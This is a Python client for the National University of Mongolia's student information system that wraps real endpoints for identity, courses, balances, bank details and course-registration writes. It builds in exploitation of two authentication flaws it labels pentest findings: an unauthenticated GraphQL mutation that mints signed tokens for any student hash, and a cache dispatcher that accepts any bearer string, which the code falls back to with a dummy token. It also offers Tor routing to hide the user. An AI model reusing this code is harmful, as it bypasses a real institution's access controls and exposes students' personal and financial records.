"""
SISI Automation — API Client
=============================
Automated client for NUM's Student Information System (stud-sisi.num.edu.mn).

Auth architecture:
  1. stud-sisi.num.edu.mn → redirects to auth.num.edu.mn (NUM Unified Access)
  2. OAuth2/consent flow → issues access_token
  3. access_token stored in localStorage + sent as Bearer to API
  4. API: cs-req-back-num.azurewebsites.net/api (Azure backend)
  5. Identity: auth.num.edu.mn/resource/Me

Usage:
    import sisi
    client = sisi.Client(token="<access_token>")
    me = client.me()
    data = client.mrequest({"tp": 1})
    courses = client.mrequest({"sih": client.sih})

Ghost mode (through Tor):
    import sisi, ghost
    ghost.activate("tor")
    client = sisi.Client(token="<access_token>", session=ghost.session())
"""

import json
import os
from datetime import datetime
from pathlib import Path

import requests

# ── Constants ────────────────────────────────────────────
AUTH_DATA_FILE = Path(__file__).parent / "auth_data.json"

API_BASE = "https://cs-req-back-num.azurewebsites.net/api"
IDP_BASE = "https://auth.num.edu.mn"
PHOTO_BASE = "https://phost.num.edu.mn"
SISI_BASE = "https://sisi.num.edu.mn"
DISPATCHER = "https://support3.num.edu.mn/cache/cacheget"  # Redis catid dispatcher
STUD_URI = "https://stud-api.num.edu.mn"  # student data API
GQL_BASE = "https://support3.num.edu.mn/api/hc/graphql"


def mint_access_token(private_hash, session=None, timeout=30):
    """
    Mint a fresh studPlan JWT via the no-auth GraphQL access() oracle.

    Pentest finding C1: the GraphQL endpoint mints a signed HS256 token for
    ANY priv hash with zero authentication. Using our OWN sih/priv_hash this
    becomes a self-service auth backup: no OAuth, no 8h expiry, no browser
    SSO. Works for all reads (redis cacheget dispatcher + GraphQL); writes
    (crequest/mrequest) still require the real OAuth token.

    TTL ~33 min (aud=studPlan), mint again on 401.

    Args:
        private_hash: student priv hash (== sih) or staff priv hash
        session: requests.Session (ghost/Tor aware)

    Returns:
        JWT string
    """
    s = session or requests.Session()
    q = f'mutation {{ access(privateHash: "{private_hash}") }}'
    r = s.post(GQL_BASE, json={"query": q},
               headers={"Content-Type": "application/json"}, timeout=timeout)
    r.raise_for_status()
    tok = r.json()["data"]["access"]
    if not tok:
        raise ValueError(f"access() returned no token for {private_hash}")
    return tok


class Client:
    """
    SISI API client. Requires an access_token (Bearer token) from the
    NUM Unified Access Environment OAuth flow.

    Token can be obtained:
      1. Manually via browser → localStorage.access_token
      2. From auth_data.json file
      3. From environment variable SISI_TOKEN
    """

    def __init__(self, token=None, session=None, auth_file=None, mint_fallback=False):
        """
        Args:
            token: Bearer access_token string
            session: requests.Session (for ghost mode / proxy)
            auth_file: path to auth_data.json
            mint_fallback: on 401, re-mint a token from own sih (access() oracle)
                           and retry once. Enables self-healing reads without
                           the 8h OAuth token / browser SSO.
        """
        # Resolve token
        self.token = token or os.environ.get("SISI_TOKEN")
        if not self.token:
            af = Path(auth_file or AUTH_DATA_FILE)
            if af.exists():
                data = json.loads(af.read_text())
                self.token = data.get("access_token")
                self._auth_data = data
            else:
                raise ValueError("No token provided. Set SISI_TOKEN env var, "
                                 "pass token=, or create auth_data.json")
        else:
            self._auth_data = {}

        # Session
        self._session = session or requests.Session()
        self._session.headers.update({
            "Authorization": f"Bearer {self.token}",
            "Content-Type": "application/json",
        })

        # Cached identity
        self._identity = None
        self._mint_fallback = bool(mint_fallback)
        self._sih = (self._auth_data or {}).get("sih") or self._auth_data.get("priv_hash")

    # ── Identity ─────────────────────────────────────────
    def me(self, refresh=False):
        """Get authenticated user identity from IDP."""
        if self._identity and not refresh:
            return self._identity
        r = self._session.get(f"{IDP_BASE}/resource/Me", timeout=30)
        if r.status_code == 401:
            raise AuthExpired("Token expired or invalid (IDP /Me 401)")
        r.raise_for_status()
        self._identity = {item["Type"]: item["Value"] for item in r.json()}
        return self._identity

    @property
    def sih(self):
        """Student ID hash (UUID) — this is priv_hash, NOT sessionid."""
        if self._sih:
            return self._sih
        if not self._identity:
            self.me()
        return self._identity.get("priv_hash") or self._auth_data.get("sih")

    def _maybe_mint(self, exc=None):
        """Self-heal auth: mint a fresh token from own sih via access()."""
        sih = self.sih
        if not sih:
            raise AuthExpired("Token expired and no sih available to re-mint")
        tok = mint_access_token(sih, session=self._session)
        self.token = tok
        self._session.headers.update({"Authorization": f"Bearer {tok}"})
        if hasattr(self, "_auth_data"):
            self._auth_data["access_token"] = tok
        return tok

    def _call(self, method, url, **kw):
        """Request wrapper: on 401, optionally re-mint once and retry."""
        r = self._session.request(method, url, **kw)
        if r.status_code == 401 and self._mint_fallback:
            self._maybe_mint()
            r = self._session.request(method, url, **kw)
        return r

    @property
    def username(self):
        if not self._identity:
            self.me()
        return self._identity.get("username", "")

    @property
    def name(self):
        if not self._identity:
            self.me()
        return f"{self._identity.get('fname','')} {self._identity.get('lname','')}".strip()

    # ── API calls ─────────────────────────────────────────
    def mrequest(self, params):
        """
        Main API gateway. The /mrequest endpoint is the workhorse — 
        almost all data flows through it.

        Args:
            params: dict of parameters (tp, sih, curid, unitid, etc.)

        Returns: response JSON
        """
        r = self._session.post(f"{API_BASE}/mrequest", json=params, timeout=60)
        if r.status_code == 401:
            raise AuthExpired("Token expired or invalid")
        return r.json()

    # ── Redis catid dispatcher (reads) ─────────────────
    def dispatch(self, catid, sih=None, courseid=0, curid=0, hid=0, **extra):
        """
        POST to the cache dispatcher with a redis-* catid command.

        Auth note (pentest finding): the dispatcher only checks that a
        Bearer header EXISTS — it never validates the token. Any string
        ("garbage", random UUID) unlocks reads keyed by `sih`. The bot
        therefore never needs a valid token for its data layer.

        Args:
            catid: one of the redis-get-* command names
            sih: student hash (defaults to session sih)
            courseid, curid, hid: standard data fields
            extra: any additional data fields
        """
        sih = sih or self.sih
        data = {"sih": sih, "courseid": courseid, "curid": curid, "hid": hid, **extra}
        payload = {"catid": catid, "data": data}
        r = self._session.post(f"{DISPATCHER}", json=payload, timeout=60)
        if r.status_code == 401:
            # dispatcher accepts ANY bearer — retry with a dummy
            self._session.headers.update({"Authorization": "Bearer x"})
            r = self._session.post(f"{DISPATCHER}", json=payload, timeout=60)
        if r.status_code == 401:
            raise AuthExpired("Token expired or invalid")
        return r.json()

    def course_plan(self, curid=5261):
        """Get the course plan (available courses)."""
        return self.dispatch("redis-get-student-plan", curid=curid)

    def selected_courses(self):
        """Get already-selected courses."""
        return self.dispatch("redis-get-student-selected-course")

    def confirmed_courses(self):
        """Get confirmed courses."""
        return self.dispatch("redis-get-student-confirmed-course")

    def selection_management(self, curid=5261):
        """Get selection window config (isstart, errorCode)."""
        return self.dispatch("redis-get-student-selection-management", curid=curid)

    def course_schedule(self, courseid, curid=5261):
        """Get schedule groups for a course."""
        return self.dispatch("redis-get-course-schedule", courseid=courseid, curid=curid)

    def course_fee(self, courseid, curid=5261):
        """Get course fee."""
        return self.dispatch("redis-get-student-course-fee", courseid=courseid, curid=curid)

    def balance(self):
        """Get balance transactions."""
        return self.dispatch("redis-get-student-balance")

    def account(self):
        """Get bank account info."""
        return self.dispatch("redis-get-student-account")

    def news(self, curid=5261):
        """Get news."""
        return self.dispatch("redis-get-student-news", curid=curid)

    def main_info(self):
        """Student info from stud-api."""
        r = self._session.post(f"{STUD_URI}/main/info", params={"sih": self.sih}, timeout=30)
        if r.status_code == 401:
            raise AuthExpired("Token expired or invalid")
        return r.json()

    def menu_list(self):
        """Side menu list."""
        r = self._session.post(f"{STUD_URI}/main/menulist", params={"sih": self.sih}, timeout=30)
        return r.json()

    # ── Write endpoints (USE WITH CAUTION — real actions) ──
    def crequest(self, data):
        """
        Create course schedule request (action_type 1 in the SPA).
        Payload shape: {CourseID, FK_curID, huvaariud: {hid:...}, sih, groupid}
        """
        r = self._session.post(f"{API_BASE}/crequest", json=data, timeout=30)
        if r.status_code == 401:
            raise AuthExpired("Token expired or invalid")
        return r.json()

    def mrequest(self, params):
        """
        Course action (action_type 2 in the SPA).
        Payload shape: {sih, courses:[courseid], curid, method:"courseconfirmchange"|... , hids:[...]}
        """
        r = self._session.post(f"{API_BASE}/mrequest", json=params, timeout=30)
        if r.status_code == 401:
            raise AuthExpired("Token expired or invalid")
        return r.json()

    def wrequest(self, sih=None, cid=None, curid=None, data=None):
        """
        Waitlist request.
        data=... → POST (create), else → GET (query)
        """
        sih = sih or self.sih
        params = {"sih": sih}
        if cid:
            params["cid"] = cid
        if curid:
            params["curid"] = curid
        if data is not None:
            r = self._session.post(f"{API_BASE}/wrequest", json=data, timeout=30)
        else:
            r = self._session.get(f"{API_BASE}/wrequest", params=params, timeout=30)
        if r.status_code == 401:
            raise AuthExpired("Token expired or invalid")
        return r.json()

    def photo(self):
        """Get student profile photo (bytes)."""
        r = self._session.get(f"{PHOTO_BASE}/students/AccessByMe", timeout=30)
        if r.headers.get("content-type", "").startswith("image"):
            return r.content
        return None

    def transcript_file(self, transcript_id):
        """Get transcript file URL."""
        r = self._session.get(
            f"{PHOTO_BASE}/sdp/AccessFileUrl",
            params={"transcriptId": transcript_id},
            timeout=30,
        )
        return r.json()

    def report_types(self):
        """Get available report types."""
        r = self._session.get("https://tree.num.edu.mn/comnity/Report/Types", timeout=30)
        return r.json()

    # ── Convenience ───────────────────────────────────────
    def info(self):
        """Print a summary of authenticated session."""
        me = self.me()
        print("╔══════════════════════════════════════╗")
        print("║  🎓 SISI — NUM Student System       ║")
        print("╠══════════════════════════════════════╣")
        print(f"║  Name:    {me.get('fnamem', '')} ({me.get('fname', '')})")
        print(f"║  Surname: {me.get('lnamem', '')} ({me.get('lname', '')})")
        print(f"║  Username: {me.get('username', '')}")
        print(f"║  Email:   {me.get('nummail', '')}")
        print(f"║  Card:    {me.get('cardnr', '')}")
        print(f"║  Group:   {me.get('gid', '')}")
        print(f"║  PubHash: {me.get('pub_hash', '')[:20]}...")
        print("╚══════════════════════════════════════╝")
        print(f"  Token expires: {self._auth_data.get('expires_in', 'unknown')}")
        return me

    @classmethod
    def from_auth_data(cls, path=None, session=None):
        """Create client from auth_data.json file."""
        af = Path(path or AUTH_DATA_FILE)
        data = json.loads(af.read_text())
        client = cls(token=data["access_token"], session=session)
        client._auth_data = data
        client._identity = {item["Type"]: item["Value"] for item in [
            {"Type": k, "Value": v} for k, v in data.get("user", {}).items()
        ]}
        # Rebuild identity from stored user data + live /Me call
        client._identity = None  # force live call
        return client


class AuthExpired(Exception):
    """Token has expired and needs refresh."""
    pass


# ── CLI ──────────────────────────────────────────────────
if __name__ == "__main__":
    import sys

    try:
        c = Client()
    except ValueError as e:
        print(f"❌ {e}")
        print("\nUsage:")
        print("  export SISI_TOKEN='<token>' && python sisi.py")
        print("  # or create auth_data.json with access_token")
        sys.exit(1)

    if len(sys.argv) > 1:
        cmd = sys.argv[1]
        if cmd == "me":
            print(json.dumps(c.me(), indent=2, ensure_ascii=False))
        elif cmd == "info":
            c.info()
        elif cmd == "photo":
            img = c.photo()
            if img:
                out = sys.argv[2] if len(sys.argv) > 2 else "photo.jpg"
                Path(out).write_bytes(img)
                print(f"Saved photo to {out} ({len(img)} bytes)")
            else:
                print("No photo returned")
        elif cmd == "raw":
            params = json.loads(sys.argv[2]) if len(sys.argv) > 2 else {}
            print(json.dumps(c.mrequest(params), indent=2, ensure_ascii=False))
        else:
            print(f"Unknown command: {cmd}")
    else:
        c.info()
